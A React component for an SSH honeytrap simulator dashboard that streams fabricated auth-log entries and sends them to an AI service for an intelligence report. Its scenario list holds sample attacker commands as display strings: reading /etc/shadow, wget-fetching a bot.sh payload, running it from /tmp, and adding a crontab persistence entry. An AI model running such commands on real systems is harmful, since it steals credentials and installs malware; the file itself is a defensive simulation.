import { useState, useEffect, useRef  } from "react";
import { analyzeHoneytrap } from '../services/geminiService';
import { useToast } from './Toast';
import { Play, Square, Trash2, ShieldAlert, Terminal as TerminalIcon } from 'lucide-react';
import ReactMarkdown from 'react-markdown';

const ATTACKERS = [
  { ip: '185.158.113.44', country: '🇷🇺', asn: 'AS44934' },
  { ip: '118.24.116.12', country: '🇨🇳', asn: 'AS45090' },
  { ip: '5.106.12.8', country: '🇮🇷', asn: 'AS43754' },
  { ip: '89.248.165.21', country: '🇳🇱', asn: 'AS202425' },
  { ip: '116.203.24.195', country: '🇩🇪', asn: 'AS24940' },
  { ip: '159.65.132.8', country: '🇸🇬', asn: 'AS14061' },
  { ip: '198.51.100.24', country: '🇺🇸', asn: 'AS396982' },
  { ip: '194.44.15.52', country: '🇺🇦', asn: 'AS15958' },
  { ip: '177.105.100.3', country: '🇧🇷', asn: 'AS26599' },
  { ip: '211.234.108.92', country: '🇰🇷', asn: 'AS9318' },
];

const SCENARIOS = [
  { level: 'INFO', msg: 'New connection to port 22' },
  { level: 'WARN', msg: 'Failed password for root from module pam_unix' },
  { level: 'WARN', msg: 'Failed password for admin' },
  { level: 'ALERT', msg: 'Accepted password for root' },
  { level: 'CRITICAL', msg: 'CMD: uname -a' },
  { level: 'CRITICAL', msg: 'CMD: cat /etc/shadow' },
  { level: 'CRITICAL', msg: 'CMD: wget http://[obfuscated]/bot.sh -O /tmp/kdevtmpfsi' },
  { level: 'CRITICAL', msg: 'CMD: chmod +x /tmp/kdevtmpfsi; /tmp/kdevtmpfsi' },
  { level: 'CRITICAL', msg: 'CMD: echo "*/5 * * * * root /tmp/kdevtmpfsi" >> /etc/crontab' },
  { level: 'INFO', msg: 'Connection closed' },
];

interface LogEntry {
  id: number;
  timestamp: string;
  ip: string;
  country: string;
  asn: string;
  level: string;
  message: string;
}

export default function Honeytrap() {
  const [logs, setLogs] = useState<LogEntry[]>([]);
  const [isRunning, setIsRunning] = useState(false);
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [report, setReport] = useState<string | null>(null);
  const logsEndRef = useRef<HTMLDivElement>(null);
  const { addToast } = useToast();

  useEffect(() => {
    let interval: any;
    if (isRunning) {
      interval = setInterval(() => {
        const attacker = ATTACKERS[Math.floor(Math.random() * ATTACKERS.length)];
        const scenario = SCENARIOS[Math.floor(Math.random() * SCENARIOS.length)];
        
        const newLog: LogEntry = {
          id: Date.now(),
          timestamp: new Date().toISOString().split('T')[1].slice(0, -1),
          ip: attacker.ip,
          country: attacker.country,
          asn: attacker.asn,
          level: scenario.level,
          message: scenario.msg
        };

        setLogs(prev => [...prev.slice(-99), newLog]); // Keep last 100 logs
      }, 1000 + Math.random() * 2000); 
    }
    return () => clearInterval(interval);
  }, [isRunning]);

  useEffect(() => {
    if (logsEndRef.current) {
        logsEndRef.current.scrollIntoView({ behavior: 'smooth' });
    }
  }, [logs]);

  const handleAnalyze = async () => {
    if (logs.length === 0) {
      addToast('No logs to analyze', 'warning');
      return;
    }
    setIsAnalyzing(true);
    setReport(null);
    try {
      const rawLogText = logs.map(l => `[${l.timestamp}] ${l.level} ${l.ip} ${l.country} ${l.asn} - ${l.message}`).join('\n');
      const analysis = await analyzeHoneytrap(rawLogText);
      setReport(analysis);
      addToast('Analysis complete', 'success');
      setIsRunning(false); 
    } catch (e: any) {
      addToast(e.message || 'Analysis failed', 'error');
    } finally {
      setIsAnalyzing(false);
    }
  };

  const getLevelColor = (level: string) => {
    switch (level) {
      case 'INFO': return 'text-cyan-400';
      case 'WARN': return 'text-orange-400';
      case 'ALERT': return 'text-fuchsia-400';
      case 'CRITICAL': return 'text-red-500 font-bold';
      default: return 'text-slate-400';
    }
  };

  return (
    <div className="space-y-6">
      <h2 className="text-3xl font-bold bg-clip-text text-transparent bg-gradient-to-r from-cyan-400 to-indigo-400">SSH Honeytrap Simulator</h2>
      
      <div className="flex flex-col lg:flex-row gap-6">
        <div className="flex-1 space-y-4">
            <div className="flex justify-between items-center bg-[#080d14] border border-slate-800 p-4 rounded-xl">
               <div className="flex items-center gap-4">
                  <TerminalIcon className="w-6 h-6 text-cyan-400" />
                  <span className="font-mono text-cyan-500 font-bold tracking-wider uppercase text-sm">server-auth.log</span>
                  <div className={`px-2 py-0.5 text-xs rounded border uppercase font-bold tracking-wider ${isRunning ? 'bg-emerald-500/20 text-emerald-500 border-emerald-500/50' : 'bg-slate-800/50 text-slate-500 border-slate-700'}`}>
                      {isRunning ? 'Listening on :22' : 'Stopped'}
                  </div>
               </div>
               <div className="flex gap-2">
                   <button 
                      onClick={() => setIsRunning(!isRunning)} 
                      className={`p-2 rounded-lg transition-colors border ${isRunning ? 'bg-red-500/20 text-red-500 border-red-500/50 hover:bg-red-500/30' : 'bg-emerald-500/20 text-emerald-500 border-emerald-500/50 hover:bg-emerald-500/30'}`}
                      title={isRunning ? "Stop" : "Start"}
                   >
                       {isRunning ? <Square className="w-5 h-5 fill-current" /> : <Play className="w-5 h-5 fill-current" />}
                   </button>
                   <button onClick={() => setLogs([])} className="p-2 bg-slate-800/50 text-slate-400 border border-slate-700 hover:text-white rounded-lg transition-colors" title="Clear">
                       <Trash2 className="w-5 h-5" />
                   </button>
               </div>
            </div>

            <div className="bg-[#050d14] border border-slate-800 rounded-xl p-4 h-[500px] overflow-y-auto font-mono text-sm shadow-[inset_0_0_20px_rgba(0,0,0,0.5)]">
               {logs.length === 0 ? (
                  <div className="text-slate-600 h-full flex items-center justify-center italic">Waiting for incoming connections...</div>
               ) : (
                  <div className="space-y-1">
                     {logs.map(log => (
                        <div key={log.id} className="whitespace-pre-wrap break-all hover:bg-slate-900/50 px-1 rounded transition-colors group">
                           <span className="text-slate-600">[{log.timestamp}]</span>{' '}
                           <span className={`w-20 inline-block ${getLevelColor(log.level)}`}>{log.level}</span>{' '}
                           <span className="text-indigo-300 w-36 inline-block">{log.ip} {log.country}</span>{' '}
                           <span className="text-slate-300">{log.message}</span>
                        </div>
                     ))}
                     <div ref={logsEndRef} />
                  </div>
               )}
            </div>

            <button 
               onClick={handleAnalyze}
               disabled={isAnalyzing || logs.length === 0}
               className="w-full py-3 bg-gradient-to-r from-cyan-600 to-indigo-600 hover:from-cyan-500 hover:to-indigo-500 text-white rounded-lg font-bold tracking-widest disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2 transition-all shadow-lg shadow-cyan-900/30 uppercase"
            >
               {isAnalyzing ? (
                  <><span className="animate-spin rounded-full h-5 w-5 border-b-2 border-white border-t-2"></span> Generating AI Report</>
               ) : (
                  <><ShieldAlert className="w-5 h-5" /> Analyze Log Activity</>
               )}
            </button>
        </div>

        <div className="flex-1">
            <div className="bg-[#080d14] border border-slate-800 rounded-xl p-6 h-full min-h-[600px] shadow-lg overflow-y-auto">
               <h3 className="text-lg font-bold text-slate-200 mb-6 flex items-center gap-2 border-b border-slate-800 pb-4 uppercase tracking-wider">
                  <ShieldAlert className="w-5 h-5 text-cyan-400" /> AI Intelligence Report
               </h3>
               
               {report ? (
                  <div className="prose prose-invert prose-cyan max-w-none prose-p:text-slate-300 prose-headings:text-slate-100 prose-li:text-slate-300 text-sm">
                     <ReactMarkdown>{report}</ReactMarkdown>
                  </div>
               ) : (
                  <div className="h-full flex flex-col items-center justify-center text-slate-500 opacity-50 pt-20">
                     <TerminalIcon className="w-16 h-16 mb-4" />
                     <p>Run analysis on collected logs to generate intelligence report</p>
                  </div>
               )}
            </div>
        </div>
      </div>
    </div>
  );
}
